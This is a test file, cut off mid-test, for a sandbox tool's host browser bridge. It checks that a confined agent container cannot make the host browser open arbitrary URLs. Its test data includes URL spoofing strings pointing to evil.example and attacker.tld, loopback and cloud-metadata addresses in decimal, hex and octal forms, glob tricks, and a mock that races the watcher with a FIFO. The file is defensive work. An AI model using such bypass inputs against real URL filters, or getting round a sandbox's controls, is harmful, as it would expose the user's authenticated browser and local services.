#!/usr/bin/env bats
# ── Browser bridge (_browser_claim_url) ───────────────────────────────────────
#
# The host-side watcher forwards URLs written by the container's open-bridge shim
# to the host browser. Each pending URL must be opened EXACTLY ONCE even when
# several watchers are alive on the same bridge dir (an orphan left by a crashed
# session plus the current one). `_browser_claim_url` enforces that with an atomic
# rename: whoever wins the `mv` opens the URL; everyone else gets nothing.
load "../setup"
setup() {
  _common_setup
  source_cli
  BRIDGE="$TEST_TEMP/.browser-open"
}
teardown() { _common_teardown; }

@test "browser bridge: claims a pending URL and consumes the file" {
  printf '%s\n' "https://example.com/x" > "$BRIDGE"
  run _browser_claim_url "$BRIDGE"
  assert_success
  assert_output "https://example.com/x"
  [ ! -f "$BRIDGE" ]  || return 1   # file consumed
}

@test "browser bridge: returns nonzero when there is nothing to claim" {
  run _browser_claim_url "$BRIDGE"   # no file exists
  assert_failure
  assert_output ""
}

@test "browser bridge: a URL is claimed by exactly ONE of two racing watchers" {
  printf '%s\n' "https://example.com/once" > "$BRIDGE"
  # First watcher wins the claim.
  run _browser_claim_url "$BRIDGE"
  assert_success
  assert_output "https://example.com/once"
  # Second watcher (the orphan) finds nothing → one host tab, not two.
  run _browser_claim_url "$BRIDGE"
  assert_failure
  assert_output ""
}

@test "browser bridge: consuming an empty bridge file is harmless" {
  : > "$BRIDGE"   # empty file
  run _browser_claim_url "$BRIDGE"
  assert_success
  assert_output ""
  [ ! -f "$BRIDGE" ]  || return 1
}

@test "browser bridge: the claim read is bounded" {
  # The box picks the file's size. An unbounded `cat` put the whole thing in a
  # shell variable and then on an `echo` into the log. The cap is far above the
  # 2048 bytes _bridge_url_host accepts, so nothing openable is ever cut.
  printf 'https://claude.ai/%s' "$(printf 'a%.0s' $(seq 1 20000))" > "$BRIDGE"
  run _browser_claim_url "$BRIDGE"
  assert_success
  [ "${#output}" -le 8192 ] || { echo "the claim read ${#output} bytes from a box-sized file"; return 1; }
}

@test "browser bridge: leaves no .opening temp file behind" {
  printf '%s\n' "https://example.com/y" > "$BRIDGE"
  _browser_claim_url "$BRIDGE" >/dev/null
  run bash -c "ls \"$TEST_TEMP\"/.browser-open.opening.* 2>/dev/null"
  assert_output ""
}

@test "browser bridge: watcher self-exits when its run dir is removed (orphan cleanup)" {
  # The fix's anti-orphan half: a watcher left behind by a crashed session must
  # stop polling once its run dir is gone (cleat rm/clean/nuke), instead of
  # spinning forever and re-opening URLs. Delete the `[ -d "$clip_dir" ]` guard
  # in _browser_watcher and this test fails (mutation-verified).
  local clip_dir="$TEST_TEMP/clip"
  mkdir -p "$clip_dir"
  _browser_watcher "$clip_dir" "true" "" >/dev/null 2>&1 &
  local wpid=$!
  sleep 1.5                                   # let it enter the poll loop
  kill -0 "$wpid" 2>/dev/null  || { echo "watcher exited prematurely"; return 1; }
  rm -rf "$clip_dir"                           # session removed → orphan must stop
  local i alive=1
  for i in 1 2 3 4 5 6 7 8 9 10; do
    if ! kill -0 "$wpid" 2>/dev/null; then alive=0; break; fi
    sleep 0.5
  done
  [ "$alive" = 1 ] && kill "$wpid" 2>/dev/null
  [ "$alive" = 0 ]  || { echo "watcher kept spinning after clip_dir removal"; return 1; }
}

@test "browser bridge: two distinct URLs both open (no same-second drop)" {
  # The old mtime-second dedup dropped a 2nd URL written in the same wall-clock
  # second. Consuming the file removes that failure mode: both are claimable.
  printf '%s\n' "https://example.com/a" > "$BRIDGE"
  run _browser_claim_url "$BRIDGE"
  assert_output "https://example.com/a"
  printf '%s\n' "https://example.com/b" > "$BRIDGE"   # same second in a fast test
  run _browser_claim_url "$BRIDGE"
  assert_output "https://example.com/b"
}

# ── Same-URL debounce (atomic per-URL marker) ─────────────────────────────────
# One user action can write the bridge file SEVERAL times (a TUI link click
# fires the open shim on press and release). The claim makes each write open
# once; the debounce makes each URL open once per window even across multiple
# writes claimed by DIFFERENT watchers: the one-click-N-tabs bug. The debounce is
# an atomic `mkdir` of a per-URL marker dir (not a read-then-write stamp), so two
# racing watchers can't both pass it. Markers self-expire by their own mtime.

@test "browser bridge: a repeat of the same URL inside the window is deduped" {
  local dir="$TEST_TEMP/clip"; mkdir -p "$dir"
  run _browser_recently_opened "$dir" "https://example.com/x"
  assert_failure   # first sighting → open it (and claim the marker)
  run _browser_recently_opened "$dir" "https://example.com/x"
  assert_success   # immediate repeat → suppressed
}

@test "browser bridge: a different URL is never debounced" {
  local dir="$TEST_TEMP/clip"; mkdir -p "$dir"
  run _browser_recently_opened "$dir" "https://example.com/x"
  assert_failure
  run _browser_recently_opened "$dir" "https://example.com/y"
  assert_failure   # distinct URL right after → still opens
}

@test "browser bridge: concurrent watchers open one URL exactly once (atomic debounce)" {
  # The one-click-TWO-tabs bug that survived the atomic claim. Two writes of the
  # SAME url (press + release) claimed by two live watchers (a login alongside a
  # session, two shells on one box, or a leaked orphan) both used to pass the old
  # read-then-write stamp before either wrote it. The atomic mkdir claim must
  # elect exactly ONE opener no matter how many fire at once. Mutation-verified
  # (mkdir → mkdir -p makes the claim non-exclusive and this fails).
  local dir="$TEST_TEMP/clip"; mkdir -p "$dir"
  local n=24 i wins
  # Every racer sweeps a marker older than the window, so on a runner slow
  # enough that the racers take longer than the window of 2 seconds a second
  # opener is elected by design (two of 24 on the first CI run). The window
  # here outlives any racer: what is held is the claim itself.
  _BROWSER_DEBOUNCE_SECS=3600
  local results="$TEST_TEMP/race_wins"; : > "$results"
  local go="$TEST_TEMP/race_go"
  for i in $(seq 1 "$n"); do
    ( while [ ! -f "$go" ]; do :; done            # barrier: maximise overlap
      if _browser_recently_opened "$dir" "https://example.com/race"; then :; else
        echo win >> "$results"                    # rc 1 = "open it" = a winner
      fi
    ) &
  done
  sleep 0.2                                        # let every racer reach the barrier
  touch "$go"
  wait
  wins="$(grep -c win "$results" 2>/dev/null)"; wins="${wins:-0}"
  [ "$wins" -eq 1 ] || { echo "expected exactly 1 opener across $n racers, got $wins"; return 1; }
}

@test "browser bridge: two watchers open one URL once where mkdir tells both yes" {
  local dir="$TEST_TEMP/clip" m
  mkdir -p "$dir"
  yes_mkdir
  run _browser_recently_opened "$dir" "https://example.com/x"
  assert_failure   # the first claims it and opens
  run _browser_recently_opened "$dir" "https://example.com/x"
  assert_success   # the second does not
  # Past the window the claim goes with its marker and the URL opens again,
  # also where a watcher killed in between left no marker.
  for m in "$dir"/.open.*; do
    touch -t 200001010000 "$m"
  done
  run _browser_recently_opened "$dir" "https://example.com/x"
  assert_failure
  for m in "$dir"/.open.*; do
    rm -f "$m/.claimed"
    touch -t 200001010000 "$m"
  done
  run _browser_recently_opened "$dir" "https://example.com/x"
  assert_failure
  for m in "$dir"/.open.*; do
    touch -t 200001010000 "$m"
  done
  _browser_sweep_stale_markers "$dir"
  run ls -A "$dir"
  assert_output ""
}

@test "browser bridge: the watcher claims a window outside the folder the box writes" {
  # The box writes the clip folder. A claim made there could be met between its
  # two steps: a FIFO at the marker's name held the watcher for good and a link
  # in the claim's place made the host write a file behind it. The stand-in
  # mkdir is a box that wins that race every time, in the folder it can write.
  local dir="$TEST_TEMP/clip" real f i
  mkdir -p "$dir"
  real="$(command -v mkdir)"
  rm -f "$MOCK_BIN/mkdir"
  cat > "$MOCK_BIN/mkdir" <<EOF
#!/bin/sh
'$real' "\$@" || exit 1
case "\$1" in "$dir"/.open.*) mkfifo "\$1/.claimed" ;; esac
exit 0
EOF
  chmod +x "$MOCK_BIN/mkdir"
  use_docker_stub
  hash -r
  cat > "$TEST_TEMP/fake_open" <<EOF
#!/usr/bin/env bash
echo "\$1" >> "$TEST_TEMP/opened.log"
EOF
  chmod +x "$TEST_TEMP/fake_open"
  # Whole and fresh before the watcher starts, so nothing waits for its start.
  printf '%s' "https://claude.ai/oauth/authorize?redirect_uri=https%3A%2F%2Fconsole.anthropic.com%2Fcb" > "$dir/.browser-open"
  _browser_watcher "$dir" "$TEST_TEMP/fake_open" "" >/dev/null 2>&1 &
  local wpid=$!
  for i in $(seq 1 100); do
    [ -s "$TEST_TEMP/opened.log" ] && break
    sleep 0.1
  done
  kill "$wpid" 2>/dev/null || true
  # Let a watcher go that stands at the FIFO, or the wait never ends.
  for f in "$dir"/.open.*/.claimed; do
    [ -p "$f" ] && : <> "$f"
  done
  wait "$wpid" 2>/dev/null || true
  run ls -A "$dir"
  assert_output ""
  run cat "$TEST_TEMP/opened.log"
  assert_output --partial "https://claude.ai/oauth/authorize"
  # The claim is there, so the next watcher of the box sees it.
  run ls -A "$TEST_TEMP"/clipclaim/.open.*
  assert_output ".claimed"
}

@test "browser bridge: the same URL opens again once the window has passed" {
  local dir="$TEST_TEMP/clip"; mkdir -p "$dir"
  run _browser_recently_opened "$dir" "https://example.com/x"
  assert_failure                                   # first sighting opens, claims a marker
  local m
  for m in "$dir"/.open.*; do touch -t 200001010000 "$m" 2>/dev/null || true; done
  run _browser_recently_opened "$dir" "https://example.com/x"
  assert_failure   # marker predates the window → swept → opens again normally
}

@test "browser bridge: a leftover marker with no readable time fails open (never wedges)" {
  # A marker left in a broken state (mtime unreadable → treated as epoch 0, far
  # past the window) must be swept, never permanently suppress a URL.
  local dir="$TEST_TEMP/clip"; mkdir -p "$dir"
  local hash; hash="$(printf '%s' "https://example.com/x" | cksum)"; hash="${hash// /_}"
  mkdir -p "$dir/.open.$hash"
  touch -t 200001010000 "$dir/.open.$hash" 2>/dev/null || true
  run _browser_recently_opened "$dir" "https://example.com/x"
  assert_failure   # ancient/broken marker must never block an open
}

@test "browser bridge: the watcher consults the debounce before opening" {
  # Retargeted onto an allowlisted origin and an auth-shaped URL. It protected
  # the ORDERING (the debounce is consulted before anything opens), and that is
  # unchanged. The fixture moved because a plain link at example.com is now
  # refused by the destination gate, so it could never reach the opener and the
  # ordering would go untested.
  local dir="$TEST_TEMP/clip"; mkdir -p "$dir"
  _browser_recently_opened() { touch "$TEST_TEMP/debounce_consulted"; return 1; }
  cat > "$TEST_TEMP/fake_open" <<EOF
#!/usr/bin/env bash
echo "\$1" >> "$TEST_TEMP/opened.log"
EOF
  chmod +x "$TEST_TEMP/fake_open"
  _browser_watcher "$dir" "$TEST_TEMP/fake_open" "" >/dev/null 2>&1 &
  local wpid=$!
  sleep 0.7                                  # let it pass the startup rm -f
  printf '%s' "https://claude.ai/oauth/authorize?redirect_uri=https%3A%2F%2Fconsole.anthropic.com%2Fcb" > "$dir/.browser-open"
  local i
  for i in 1 2 3 4 5 6 7 8 9 10; do
    [ -f "$TEST_TEMP/opened.log" ] && break
    sleep 0.5
  done
  kill "$wpid" 2>/dev/null || true
  wait "$wpid" 2>/dev/null || true
  [ -f "$TEST_TEMP/opened.log" ]        || { echo "URL never opened"; return 1; }
  [ -f "$TEST_TEMP/debounce_consulted" ] || { echo "watcher skipped the debounce"; return 1; }
}

@test "browser bridge: watcher self-exits when its spawning cleat process dies" {
  # The accumulation half of the one-click-N-tabs bug: a watcher whose cleat
  # process was SIGKILL'd (closed terminal) skips the cleanup trap and used to
  # poll forever: every crashed session added one more tab per click. The
  # liveness check reaps it within a poll tick.
  local dir="$TEST_TEMP/clip"; mkdir -p "$dir"
  cat > "$TEST_TEMP/spawner.sh" <<EOF
source "$TEST_TEMP/cli_stripped"
_browser_watcher "$dir" "true" "" >/dev/null 2>&1 &
echo "\$!" > "$TEST_TEMP/watcher_pid"
kill -9 \$\$
EOF
  sed 's/^set -euo pipefail$/:/' "$CLI" > "$TEST_TEMP/cli_stripped"
  bash "$TEST_TEMP/spawner.sh" 2>/dev/null || true
  local wpid dead=0
  wpid="$(cat "$TEST_TEMP/watcher_pid")"
  process_exited "$wpid" && dead=1
  # Unconditional reap: a live straggler holds bats' fd and hangs the file.
  kill "$wpid" 2>/dev/null || true
  [ "$dead" = 1 ] || { echo "watcher outlived its dead parent"; return 1; }
}

# ── No-duplicate bridge policy (CLEAT_BROWSER_BRIDGE) ──────────────────────────
# A clicked link is opened by the HOST TERMINAL itself (it makes URLs clickable);
# the in-container `open` shim ALSO writes the bridge, so the watcher opening it
# again is a second tab ~0.5s later. The watcher cannot see the terminal's open,
# so on an interactive terminal it DEFERS plain links to the terminal. Auth URLs
# (a localhost OAuth callback the user never clicks) and non-interactive sessions
# (nothing else opens them) always open via the bridge. CLEAT_BROWSER_BRIDGE
# overrides: always = open everything (pre-toggle behavior), off = open nothing.

@test "bridge mode: defaults to auto when unset" {
  unset CLEAT_BROWSER_BRIDGE
  run _browser_bridge_mode
  assert_output "auto"
}

@test "bridge mode: honors always and off, and falls back to auto on a typo" {
  CLEAT_BROWSER_BRIDGE=always run _browser_bridge_mode
  assert_output "always"
  CLEAT_BROWSER_BRIDGE=off run _browser_bridge_mode
  assert_output "off"
  CLEAT_BROWSER_BRIDGE=banana run _browser_bridge_mode    # unknown never wedges
  assert_output "auto"
}

@test "bridge policy: auto DEFERS a plain link on an interactive terminal (no duplicate)" {
  # mode=auto, host_opens_clicks=1, is_auth=0 -> the terminal owns it -> defer.
  run _browser_should_open auto 1 0
  assert_failure
}

@test "bridge policy: auto OPENS an auth URL even on an interactive terminal" {
  # Retargeted for the destination gate. It protected the rule that the user
  # never clicks an auth URL, so the bridge and the callback proxy own it. That
  # rule is unchanged, but the call now carries a fourth argument: an auth URL
  # at a destination that is NOT on the allowlist opens nothing, which is what
  # the gate exists for. The is_auth=1, dest=0 case has its own test below.
  run _browser_should_open auto 1 1 1
  assert_success
}

@test "bridge policy: auto DEFERS a plain link when no terminal is attached" {
  # Retargeted, and this one is a behaviour CHANGE rather than a new argument.
  # It protected "off a TTY nothing else opens the link, so the bridge must".
  # That window is cleat login (host_opens_clicks=0 unconditionally), a pipe,
  # cron, CI and nohup, which is the unattended overnight run. With nobody
  # watching the browser there is no user value in opening a plain link the box
  # chose, and it is exactly the exfiltration primitive. `always` restores the
  # old behaviour in one line for anyone who wants it, which the test below pins.
  run _browser_should_open auto 0 0 1
  assert_failure
  run _browser_should_open always 0 0 1
  assert_success
}

@test "bridge policy: always opens every URL; off opens none" {
  run _browser_should_open always 1 0   # plain + interactive: forced open
  assert_success
  run _browser_should_open always 0 0
  assert_success
  run _browser_should_open off 0 1      # even an auth URL: off opens nothing
  assert_failure
  run _browser_should_open off 0 0
  assert_failure
}

# ── _is_auth_url: OAuth URL classification ──────────────────────────────────
# Auth means an allowlisted origin plus a query redirect_uri that decodes to an
# absolute http(s) URL, NOT "has a loopback callback": Claude Code's code-paste
# login flow points redirect_uri at platform.claude.com (console.anthropic.com
# in older releases) and still must auto-open (the user cannot click a URL
# claude emits programmatically through the open shim).

@test "auth url: loopback authorize URL classifies as auth" {
  run _is_auth_url "https://claude.ai/oauth/authorize?client_id=x&redirect_uri=http%3A%2F%2Flocalhost%3A45454%2Fcallback&scope=a"
  assert_success
}

@test "auth url: code-paste authorize URL (console callback, no loopback) classifies as auth" {
  run _is_auth_url "https://claude.ai/oauth/authorize?code=true&client_id=x&redirect_uri=https%3A%2F%2Fconsole.anthropic.com%2Foauth%2Fcode%2Fcallback&scope=user"
  assert_success
}

@test "auth url: redirect_uri as the first query param classifies as auth" {
  # Retargeted onto an allowlisted origin. It protected the PARSING rule, that
  # redirect_uri is recognised when it is the first query parameter (a `?`
  # rather than an `&` in front of it), and that half is unchanged. The origin
  # moved because auth now requires one: example.test is not somewhere Cleat
  # will point a browser, so the old fixture can no longer be auth by
  # definition. The `?`-versus-`&` distinction is what this test still guards.
  run _is_auth_url "https://claude.ai/authorize?redirect_uri=https%3A%2F%2Fconsole.anthropic.com%2Fcb"
  assert_success
  run _is_auth_url "https://claude.ai/authorize?a=1&redirect_uri=https%3A%2F%2Fconsole.anthropic.com%2Fcb"
  assert_success
}

@test "auth url: plain links do not classify as auth" {
  run _is_auth_url "https://example.com/docs/oauth"
  assert_failure
  run _is_auth_url "https://example.com/redirect_uris"
  assert_failure
  # redirect_uri in the PATH, not as a query param, is not an OAuth request
  run _is_auth_url "https://example.com/path/redirect_uri=abc"
  assert_failure
}


# ── the destination gate ────────────────────────────────────────────────────
#
# The box writes a URL and the HOST opens it, in the host's browser, with the
# host's cookies. Everything below is about the one question that gate answers:
# where is that browser allowed to go.

@test "url host: parses the authority out of an ordinary URL" {
  run _bridge_url_host "https://claude.ai/oauth/authorize?x=1#frag"
  assert_success
  assert_output "claude.ai"
}

@test "url host: folds case, because DNS does and bash 3.2 has no \${var,,}" {
  run _bridge_url_host "HTTPS://CLAUDE.AI/x"
  assert_success
  assert_output "claude.ai"
}

@test "url host: userinfo is rejected, never stripped" {
  # https://claude.ai@evil.example/ has the ATTACKER's host to the right of the
  # @. Taking ${authority%%@*} hands back `claude.ai`, which is the name they
  # chose for exactly this reason.
  run _bridge_url_host "https://claude.ai@evil.example/"
  assert_failure
  run _bridge_url_host "https://user:pw@evil.example/"
  assert_failure
}

@test "url host: a port is cut, an IPv6 literal is refused" {
  run _bridge_url_host "https://claude.ai:8443/x"
  assert_success
  assert_output "claude.ai"
  # Success must always mean "this is a hostname" for every later caller.
  run _bridge_url_host "https://[::1]/x"
  assert_failure
  run _bridge_url_host "http://[2606:4700::1111]:8080/"
  assert_failure
}

@test "url host: only http and https, and only up to 2048 bytes" {
  local scheme
  for scheme in ftp file javascript data; do
    run _bridge_url_host "${scheme}://claude.ai/x"
    assert_failure
  done
  run _bridge_url_host "https://"
  assert_failure
  run _bridge_url_host "https://$(printf 'a%.0s' $(seq 1 3000)).example.com/"
  assert_failure
}

@test "url host: an authority byte outside the charset is refused" {
  # One rule covers a percent-encoded authority, a backslash, an underscore, a
  # space and every non-ASCII confusable.
  run _bridge_url_host "https://claude%2eai.evil.example/"
  assert_failure
  run _bridge_url_host "https://claude.ai\\@evil.example/"
  assert_failure
  run _bridge_url_host "https://claude_ai.example/"
  assert_failure
  run _bridge_url_host "https://xn--clude-mua.ai/"   # punycode is ASCII, so it parses
  assert_success
}

@test "url host: a trailing dot is a different string for the same name" {
  # claude.ai. resolves and never equals the list entry claude.ai.
  run _bridge_url_host "https://claude.ai./x"
  assert_failure
  run _bridge_url_host "https://.claude.ai/x"
  assert_failure
  run _bridge_url_host "https://claude..ai/x"
  assert_failure
}

@test "origin gate: every shipped origin is allowed by exact host" {
  local o
  for o in $_BROWSER_ORIGINS; do
    run _bridge_dest_allowed "https://${o}/some/path?q=1"
    assert_success
  done
}

@test "origin gate: the shipped list is exactly the catalogued set" {
  # The test above loops over the list itself, so it proves the gate matches
  # whatever the list holds. This pins what it holds: a dropped vendor stops
  # auto-opening its login, and an added host widens what the box can open.
  run bash -c 'printf "%s\n" $1 | LC_ALL=C sort' _ "$_BROWSER_ORIGINS"
  assert_success
  assert_output "$(printf '%s\n' \
    accounts.google.com app.netlify.com app.planetscale.com app.pulumi.com \
    app.terraform.io auth.openai.com claude.ai claude.com cli-auth.heroku.com \
    console.anthropic.com dash.cloudflare.com github.com gitlab.com \
    login.docker.com login.microsoftonline.com microsoft.com \
    platform.claude.com sentry.io www.npmjs.com)"
}

@test "origin gate: a near miss is not a match" {
  # Exact membership, never a suffix: a *claude.ai pattern also matches
  # evilclaude.ai, which is how an origin allowlist usually fails.
  local bad
  for bad in evilclaude.ai claude.ai.evil.tld githubb.com github.com.evil.tld \
             wwww.npmjs.com npmjs.com sub.claude.ai; do
    run _bridge_dest_allowed "https://${bad}/x"
    assert_failure
  done
}

@test "origin gate: api.anthropic.com is deliberately NOT on the list" {
  # An API host is never a browser destination. Including it is the
  # API-versus-browser confusion that widens the surface and still fails to work.
  run _bridge_dest_allowed "https://api.anthropic.com/v1/messages"
  assert_failure
}

@test "origin gate: loopback and private space are refused on the opened URL" {
  # Allowed by the list and still refused. Without this the rule would be
  # indistinguishable from "none of these happen to be shipped defaults", and a
  # user could hand the box an authenticated navigation into a service on their
  # own machine with one env var.
  CLEAT_BROWSER_ORIGINS="localhost 127.0.0.1 10.1.2.3 192.168.1.1 172.16.0.1 printer.local"
  local h
  for h in localhost 127.0.0.1 127.1.2.3 0.0.0.0 169.254.169.254 \
           10.1.2.3 192.168.1.1 172.16.0.1 172.31.255.1 printer.local; do
    run _bridge_dest_allowed "http://${h}:8080/x"
    assert_failure
  done
  # Outside the private ranges, so only the allowlist decides.
  run _bridge_host_is_local "172.15.0.1"
  assert_failure
  run _bridge_host_is_local "172.32.0.1"
  assert_failure

  # The env and config readers already drop a local host before it reaches the
  # list, so the loop above cannot tell whether _bridge_dest_allowed's OWN
  # loopback check does any work: the origin check would deny it anyway. That is
  # the shape a mutation cannot see. Force the origin check to PASS, so the only
  # thing that can still refuse a loopback or private host is the check inside
  # _bridge_dest_allowed. Removing that line then OPENS the URL, which is the
  # whole danger: an authenticated navigation into a service on the host.
  _bridge_origin_allowed() { return 0; }
  for h in localhost sub.localhost 127.0.0.1 127.1.2.3 0.0.0.0 \
           169.254.169.254 10.1.2.3 192.168.1.1 172.16.0.1 172.31.255.1 \
           printer.local 2130706433 0177.0.0.1; do
    run _bridge_dest_allowed "http://${h}:8080/x"
    assert_failure
  done
  # Control: a genuine public host with the origin check forced on still opens,
  # so the loop fails for the right reason and not because the stub denies all.
  run _bridge_dest_allowed "https://claude.ai/oauth"
  assert_success
}

@test "origin gate: an IPv4 address written as one number, in hex or in octal is refused" {
  # The loopback rule matched dotted text, and a browser does not. WHATWG URL
  # parsing reads 2130706433, 0x7f000001, 0177.0.0.1 and 127.1 as 127.0.0.1,
  # and 0 as 0.0.0.0, so each was an authenticated navigation into the host that
  # the text test waved through.
  local h
  for h in 2130706433 0x7f000001 0177.0.0.1 127.1 0 0x7f.0.0.1; do
    run cmd_browser allow "$h"
    assert_failure
  done
  CLEAT_BROWSER_ORIGINS="2130706433 0x7f000001 0177.0.0.1 127.1 0 0x7f.0.0.1"
  for h in 2130706433 0x7f000001 0177.0.0.1 127.1 0 0x7f.0.0.1; do
    run _bridge_dest_allowed "http://${h}:8080/x"
    assert_failure
  done
  # A plain dotted quad outside the ranges is still just a host the list decides.
  # (203.0.113.255 stood here until round U of v1.7.1 refused the documentation
  # networks, so the public address beside that one stands in its place.)
  run _bridge_host_is_local "8.8.8.8"
  assert_failure
  run _bridge_host_is_local "203.0.114.0"
  assert_failure
}

@test "origin gate: a loopback redirect_uri VALUE still parses (hands-free login)" {
  # The loopback rule is about the authority of the URL that is OPENED. Applying
  # it to redirect_uri would kill the callback proxy and the login with it.
  run _extract_callback_port "https://claude.ai/oauth/authorize?redirect_uri=http%3A%2F%2Flocalhost%3A45454%2Fcallback"
  assert_success
  assert_output "45454"
}

@test "origins env: CLEAT_BROWSER_ORIGINS APPENDS, it never replaces" {
  # The single most important property of this variable: a user who sets it to
  # add one origin must not silently lose claude.ai and break their own login.
  CLEAT_BROWSER_ORIGINS="auth.example.com"
  run _bridge_dest_allowed "https://auth.example.com/authorize"
  assert_success
  run _bridge_dest_allowed "https://claude.ai/oauth/authorize"
  assert_success
}

@test "origins env: commas, whitespace and full URLs are all accepted" {
  CLEAT_BROWSER_ORIGINS="a.example.com, https://b.example.com/ignored  c.example.com"
  local h
  for h in a.example.com b.example.com c.example.com; do
    run _bridge_dest_allowed "https://${h}/x"
    assert_success
  done
}

@test "origins env: an upper-case scheme is a scheme and a non-http one is refused" {
  # Only a lower-case http:// or https:// was recognised as a URL, so
  # HTTPS://a.example.com was read as a bare host and its host came back as
  # `https`, and ftp://b.example.com allowed a host called `ftp`. Same in the
  # config file and in cleat browser allow.
  CLEAT_BROWSER_ORIGINS="HTTPS://a.example.com ftp://b.example.com"
  mkdir -p "$(dirname "$CLEAT_GLOBAL_CONFIG")"
  printf '[browser]\norigin = Http://c.example.com/\n' > "$CLEAT_GLOBAL_CONFIG"
  run _bridge_dest_allowed "https://a.example.com/x"
  assert_success
  run _bridge_dest_allowed "https://c.example.com/x"
  assert_success
  local h
  for h in https http ftp b.example.com; do
    run _bridge_dest_allowed "https://${h}/x"
    assert_failure
  done
  run _bridge_origins_from_env bad
  assert_output --partial "ftp://b.example.com"
  run cmd_browser allow HTTPS://d.example.com
  assert_success
  assert_output --partial "d.example.com"
  run cmd_browser allow ftp://e.example.com
  assert_failure
  run _bridge_dest_allowed "https://d.example.com/x"
  assert_success
}

@test "origins env: a malformed entry is dropped, never treated as a wildcard" {
  CLEAT_BROWSER_ORIGINS="*.example.com  evil example.com@attacker.tld  ok.example.com"
  run _bridge_dest_allowed "https://anything.example.com/x"
  assert_failure
  run _bridge_dest_allowed "https://attacker.tld/x"
  assert_failure
  run _bridge_dest_allowed "https://ok.example.com/x"
  assert_success
  # And it is named, or it reads as "I allowed it and it still does not work".
  run _bridge_origins_from_env bad
  assert_output --partial "*.example.com"
}

@test "origins env: a wildcard entry is never expanded against the working directory" {
  # The split was an unquoted `for e in $raw` with globbing on, and the watcher
  # runs in the project folder, which the box writes. A file named
  # `evil.tld#.example.com` turned `*.example.com` into an entry whose authority
  # is evil.tld, and `*` alone allowed every file name in the folder.
  mkdir -p "$TEST_TEMP/globcwd"
  : > "$TEST_TEMP/globcwd/evil.tld#.example.com"
  : > "$TEST_TEMP/globcwd/evil.example"
  cd "$TEST_TEMP/globcwd"
  CLEAT_BROWSER_ORIGINS="*.example.com *"
  run _bridge_dest_allowed "https://evil.tld/x"
  assert_failure
  run _bridge_dest_allowed "https://evil.example/x"
  assert_failure
  run _bridge_origins_from_env bad
  assert_output --partial "*.example.com"
  # Globbing is back on for the caller once the split is done.
  _bridge_origins_from_env ok > /dev/null
  local seen=( "$TEST_TEMP/globcwd"/evil.* )
  run printf '%s\n' "${#seen[@]}"
  assert_output "2"
}

@test "origins env: an absurd value is ignored rather than walked per claim" {
  CLEAT_BROWSER_ORIGINS="$(printf 'a.example.com %.0s' $(seq 1 400))"
  run _bridge_origins_from_env ok
  assert_output ""
  run _bridge_dest_allowed "https://claude.ai/x"
  assert_success
}

@test "origins config: the GLOBAL config adds an origin, the project .cleat never does" {
  # /workspace/.cleat is a file the caged agent edits as ordinary work, so an
  # allowlist it can write is not an allowlist. The trust prompt does not save
  # it either: that prompt's subject line names capabilities.
  #
  # The project file has to sit where a regression would read it. Written to a
  # directory nothing resolves, an ADDED project read passed this test. So the
  # project is resolved (_RESOLVED_PROJECT) and is the working directory, and
  # the global config exists, because its reader returns before any read when
  # the file is missing.
  mkdir -p "$(dirname "$CLEAT_GLOBAL_CONFIG")"
  printf '[browser]\norigin = fromglobal.example.com\n' > "$CLEAT_GLOBAL_CONFIG"
  printf '[browser]\norigin = fromproject.example.com\n' > "$TEST_TEMP/.cleat"
  cd "$TEST_TEMP"
  _RESOLVED_PROJECT="$TEST_TEMP"
  CLEAT_BROWSER_ORIGINS="fromenv.example.com"
  run _bridge_dest_allowed "https://fromglobal.example.com/x"
  assert_success
  run _bridge_dest_allowed "https://fromenv.example.com/x"
  assert_success
  run _bridge_dest_allowed "https://fromproject.example.com/x"
  assert_failure
}

@test "browser origins: an egress section never widens the browser origin list" {
  # The browser gate's origins are their own list, never the union with an
  # egress allowlist: a host allowed for the box's traffic is not a host the
  # box may open in the user's browser. Planted in both configs, the project's
  # included, because each is a place a later change could read it from.
  mkdir -p "$(dirname "$CLEAT_GLOBAL_CONFIG")"
  printf '[browser]\norigin = fromglobal.example.com\n' > "$CLEAT_GLOBAL_CONFIG"
  cd "$TEST_TEMP"
  _RESOLVED_PROJECT="$TEST_TEMP"
  local before
  before="$(_bridge_origins_effective)"
  printf '\n[egress]\nmode = strict\nallow = egress-only.example.com\n' >> "$CLEAT_GLOBAL_CONFIG"
  printf '[egress]\nallow = project-egress.example.com\n' > "$TEST_TEMP/.cleat"
  run _bridge_origins_effective
  assert_success
  assert_output "$before"
  run _bridge_dest_allowed "https://egress-only.example.com/x"
  assert_failure
}

@test "browser origins print names the open redirect residual" {
  run _browser_origins_print
  assert_success
  assert_output --partial "An allowed origin that runs an OAuth redirect can still forward the"
  assert_output --partial "browser onward. The list bounds the first hop, never the last."
}

@test "origins config: cleat browser allow writes it and keeps the rest of the file" {
  mkdir -p "$(dirname "$CLEAT_GLOBAL_CONFIG")"
  printf '[caps]\ndocker\n' > "$CLEAT_GLOBAL_CONFIG"
  run cmd_browser allow auth.example.com
  assert_success
  run _bridge_dest_allowed "https://auth.example.com/x"
  assert_success
  run cat "$CLEAT_GLOBAL_CONFIG"
  assert_output --partial "[caps]"
  assert_output --partial "docker"
  # Twice is idempotent, not a duplicate.
  run cmd_browser allow auth.example.com
  assert_success
  assert_output --partial "already allowed"
}

@test "origins config: cleat browser allow persists a host that is only in the env var" {
  # A host set for this shell through CLEAT_BROWSER_ORIGINS read as "already
  # allowed" and nothing was written, so the allow vanished with the variable.
  mkdir -p "$(dirname "$CLEAT_GLOBAL_CONFIG")"
  : > "$CLEAT_GLOBAL_CONFIG"
  CLEAT_BROWSER_ORIGINS="envonly.example.com"
  run cmd_browser allow envonly.example.com
  assert_success
  refute_output --partial "already allowed"
  run cat "$CLEAT_GLOBAL_CONFIG"
  assert_output --partial "[browser]"
  assert_output --partial "origin = envonly.example.com"
  # A shipped origin is still already allowed and writes nothing.
  : > "$CLEAT_GLOBAL_CONFIG"
  run cmd_browser allow claude.ai
  assert_success
  assert_output --partial "already allowed"
  run cat "$CLEAT_GLOBAL_CONFIG"
  assert_output ""
}

@test "origins config: cleat browser allow keeps every origin added before it" {
  # The rewrite stored an existing line as everything after the word origin,
  # " = host", and wrote it back behind a fresh "origin = ". Each allow added one
  # more "= " to every earlier line, so only the newest origin still parsed. A
  # comment or another key in the section came back as an origin too.
  mkdir -p "$(dirname "$CLEAT_GLOBAL_CONFIG")"
  printf '[browser]\n# added for the vpn login\nnote = keep me\norigin = seeded.example.com\n' > "$CLEAT_GLOBAL_CONFIG"
  run cmd_browser allow a.example.com
  assert_success
  run cmd_browser allow b.example.com
  assert_success
  local h
  for h in seeded.example.com a.example.com b.example.com; do
